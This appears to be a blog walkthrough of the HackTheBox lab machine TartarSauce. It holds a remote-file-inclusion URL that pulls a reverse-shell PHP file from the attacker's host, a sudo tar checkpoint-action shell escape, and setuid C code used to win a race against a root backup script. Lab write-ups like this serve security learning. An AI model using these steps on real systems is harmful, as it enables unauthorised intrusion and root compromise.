---
title: "Hackthebox TartarSauce Walkthrough"
description: "Hackthebox TartarSauce Walkthrough"
date: 2026-12-03 10:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,TartarSauce,Walkthrough,Linux]
image :
    path : /assets/img/tartarsauce/banner.png
---

- TartarSauce is a Linux Medium Level Machine running a WordPress install with a vulnerable plugin . we use a remote file inclusion in the gwolle-gb plugin to land a shell , abuse a sudo tar rule to become onuma , and finally win a race against a root backup script to swap in a setuid binary and get root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- starting with nmap .

```
──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/TartarSauce]
└─$ nmap -sC -sV -p- 10.129.1.185 
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Landing Page
| http-robots.txt: 5 disallowed entries 
| /webservices/monstra-3.0.4/ /webservices/easy-file-uploader/ 
|_/webservices/developmental/ /webservices/phpmyadmin/
```

- only http , but the robots.txt hints at a bunch of webservices paths . enumerating them i found a WordPress install under /webservices/wp and an old monstra cms .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/TartarSauce]
└─$ feroxbuster --url http://10.129.1.185/ -x .php,.env,.git  
301      GET        9l       28w      321c http://10.129.1.185/webservices/wp => http://10.129.1.185/webservices/wp/
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- scanning the WordPress install aggressively for plugins turned up gwolle-gb 2.3.10 , which is affected by a remote file inclusion through its abspath parameter . it will happily include a php file hosted on my machine , so i set up a listener , dropped a reverse shell named wp-load.php on a python http server and triggered the include .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/TartarSauce]
└─$ wpscan --url http://10.129.7.200:80/webservices/wp -e ap --plugins-detection aggressive
[+] gwolle-gb
 | Version: 2.3.10 (100% confidence)
```

```
http://tartarsauce.htb/webservices/wp/wp-content/plugins/gwolle-gb/frontend/captcha/ajaxresponse.php?abspath=http://10.10.14.69:8000/
```

- that gave me a shell as www-data .

```
www-data@TartarSauce:/$ 
```

- checking sudo rights , www-data can run tar as the onuma user . tar has a well known GTFOBins trick using the checkpoint action to execute a command , so i used it to pop a shell as onuma and read the user flag .

```
www-data@TartarSauce:/$ sudo -u onuma /bin/tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
$ whoami
onuma
```

```
onuma@TartarSauce:~$ cat user.txt 
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- running pspy as onuma showed a root owned script called backuperer running every five minutes . reading it , the script backs up the webroot into a random tmp file as onuma , sleeps 30 seconds , then extracts that archive as root and diffs it against the webroot .

```
onuma@TartarSauce:/usr/sbin$ cat /usr/sbin/backuperer
# Backup onuma website dev files.
/usr/bin/sudo -u onuma /bin/tar -zcvf $tmpfile $basedir &
# Added delay to wait for backup to complete if large files get added.
/bin/sleep 30
/bin/mkdir $check
/bin/tar -zxvf $tmpfile -C $check
```

- the weakness is that window between the archive being created and being extracted by root . i can build my own malicious gzip archive that contains a setuid-root shell binary , and during the sleep i swap it in place of the tmp file . when root extracts it , my setuid binary lands on disk owned by root with the suid bit , and running it gives me a root shell .

```c
#include <unistd.h>
int main()
{
    setuid(0);
    execl("/bin/bash", "bash", (char *)NULL);
    return 0;
}
```

```
gcc -m32 -static  -o setuid setuid.c
```

- after swapping the archive at the right moment , the setuid binary appeared in the extraction directory and running it dropped me to root .

```
onuma@TartarSauce:/var/tmp/check/var/www/html$ ./setuid 
root@TartarSauce:/var/tmp/check/var/www/html# cat /root/root.txt 
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
